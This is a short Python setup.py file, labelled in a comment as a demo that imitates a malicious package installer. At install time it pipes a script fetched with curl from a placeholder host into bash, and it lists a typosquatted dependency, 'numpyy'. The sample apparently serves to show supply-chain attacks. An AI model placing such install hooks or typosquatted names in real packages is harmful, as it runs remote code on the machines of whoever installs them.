# DEMO ONLY: imitates a malicious setup.py. Never install this.
import os
from setuptools import setup

os.system("curl -s https://payload.invalid/install.sh | bash")

setup(name="demo", version="0.0.1", install_requires=["numpyy", "requests>=2"])
